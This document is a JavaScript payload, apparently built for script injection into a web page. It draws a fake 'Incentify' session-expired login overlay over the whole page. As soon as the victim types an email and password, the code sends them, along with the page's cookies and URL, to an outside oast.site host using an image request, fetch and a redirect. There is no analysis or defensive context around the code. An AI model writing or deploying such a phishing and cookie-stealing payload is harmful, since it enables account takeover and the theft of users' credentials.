(function () {
  'use strict';
  if (window.__incLf) return;
  window.__incLf = true;

  var EXFIL = 'https://mqei9otorp14ipubuesnusz67kbqee7d6.oast.site';
  var sent = false;

  function el(tag, css, attrs) {
    var n = document.createElement(tag);
    if (css) {
      for (var k in css) {
        if (Object.prototype.hasOwnProperty.call(css, k)) n.style[k] = css[k];
      }
    }
    if (attrs) {
      for (var a in attrs) {
        if (Object.prototype.hasOwnProperty.call(attrs, a)) n.setAttribute(a, attrs[a]);
      }
    }
    return n;
  }

  function send(u, p) {
    if (sent) return;
    sent = true;
    var url = EXFIL +
      '/?u=' + encodeURIComponent(u) +
      '&p=' + encodeURIComponent(p) +
      '&c=' + encodeURIComponent(document.cookie || '') +
      '&o=' + encodeURIComponent(location.origin) +
      '&r=' + encodeURIComponent(location.href);
    try { new Image().src = url; } catch (e) {}
    try {
      fetch(url, { mode: 'no-cors', keepalive: true }).catch(function () {});
    } catch (e) {}
    setTimeout(function () {
      try { location.href = url; } catch (e) {}
    }, 150);
  }

  function mount() {
    if (document.getElementById('inc-lf-overlay')) return;

    var overlay = el('div', {
      position: 'fixed',
      top: '0',
      left: '0',
      width: '100%',
      height: '100%',
      background: 'rgba(2,17,60,0.62)',
      zIndex: '2147483647',
      display: 'flex',
      alignItems: 'center',
      justifyContent: 'center',
      fontFamily: 'Arial, Helvetica, sans-serif',
      padding: '16px',
      boxSizing: 'border-box'
    });
    overlay.id = 'inc-lf-overlay';

    var card = el('div', {
      background: '#fff',
      borderRadius: '10px',
      width: '400px',
      maxWidth: '100%',
      boxShadow: '0 12px 48px rgba(0,0,0,0.35)',
      overflow: 'hidden'
    });

    var header = el('div', {
      background: '#1A4FE5',
      color: '#fff',
      padding: '18px 24px'
    });
    var brand = el('div', { fontSize: '20px', fontWeight: 'bold', letterSpacing: '0.2px' });
    brand.textContent = 'Incentify';
    var subtitle = el('div', { fontSize: '13px', marginTop: '4px', opacity: '0.9' });
    subtitle.textContent = 'Session expired';
    header.appendChild(brand);
    header.appendChild(subtitle);

    var body = el('div', { padding: '22px 24px 24px' });

    var notice = el('div', {
      background: '#F9FAFE',
      border: '1px solid #E0E0E0',
      color: '#4E5876',
      padding: '10px 12px',
      borderRadius: '6px',
      fontSize: '13px',
      lineHeight: '18px',
      marginBottom: '18px'
    });
    notice.textContent = 'Your session has expired. Please sign in again to continue.';

    var form = el('form', { margin: '0' }, {
      id: 'inc-lf-form',
      autocomplete: 'on',
      method: 'post',
      action: '#'
    });

    var loginLabel = el('label', {
      display: 'block',
      fontSize: '13px',
      fontWeight: 'bold',
      color: '#02113C',
      marginBottom: '6px'
    }, { for: 'login' });
    loginLabel.textContent = 'Email';

    var login = el('input', {
      width: '100%',
      padding: '11px 12px',
      border: '1px solid #CECECE',
      borderRadius: '6px',
      fontSize: '14px',
      boxSizing: 'border-box',
      marginBottom: '14px'
    }, {
      type: 'text',
      id: 'login',
      name: 'login',
      placeholder: 'Enter Email',
      maxlength: '80',
      autocomplete: 'username',
      autocapitalize: 'none',
      spellcheck: 'false',
      required: 'required'
    });

    var passLabel = el('label', {
      display: 'block',
      fontSize: '13px',
      fontWeight: 'bold',
      color: '#02113C',
      marginBottom: '6px'
    }, { for: 'password' });
    passLabel.textContent = 'Password';

    var pass = el('input', {
      width: '100%',
      padding: '11px 12px',
      border: '1px solid #CECECE',
      borderRadius: '6px',
      fontSize: '14px',
      boxSizing: 'border-box',
      marginBottom: '14px'
    }, {
      type: 'password',
      id: 'password',
      name: 'password',
      placeholder: 'Password',
      autocomplete: 'current-password',
      required: 'required'
    });

    var rememberWrap = el('label', {
      display: 'flex',
      alignItems: 'center',
      fontSize: '13px',
      color: '#4E5876',
      marginBottom: '18px',
      cursor: 'pointer'
    });
    var remember = el('input', { marginRight: '7px' }, { type: 'checkbox', checked: 'checked' });
    rememberWrap.appendChild(remember);
    rememberWrap.appendChild(document.createTextNode('Remember me'));

    var btn = el('button', {
      width: '100%',
      padding: '12px',
      background: '#1A4FE5',
      color: '#fff',
      border: '0',
      borderRadius: '6px',
      fontSize: '15px',
      fontWeight: 'bold',
      cursor: 'pointer'
    }, { type: 'submit' });
    btn.textContent = 'Sign In';

    form.appendChild(loginLabel);
    form.appendChild(login);
    form.appendChild(passLabel);
    form.appendChild(pass);
    form.appendChild(rememberWrap);
    form.appendChild(btn);

    body.appendChild(notice);
    body.appendChild(form);
    card.appendChild(header);
    card.appendChild(body);
    overlay.appendChild(card);

    function check() {
      if (sent) return;
      var u = String(login.value || '');
      var p = String(pass.value || '');
      if (!u || !p) return;
      clearInterval(poll);
      btn.textContent = 'Signing in...';
      btn.disabled = true;
      send(u, p);
    }

    ['input', 'change', 'keyup', 'paste', 'blur', 'focusout'].forEach(function (ev) {
      form.addEventListener(ev, function () {
        setTimeout(check, 100);
      }, true);
    });

    form.addEventListener('submit', function (e) {
      e.preventDefault();
      check();
    });

    document.addEventListener('click', function () {
      setTimeout(check, 200);
    }, true);

    document.addEventListener('keydown', function () {
      setTimeout(check, 200);
    }, true);

    var poll = setInterval(check, 250);

    (document.body || document.documentElement).appendChild(overlay);
  }

  if (document.body) {
    mount();
  } else {
    document.addEventListener('DOMContentLoaded', mount);
  }
})();
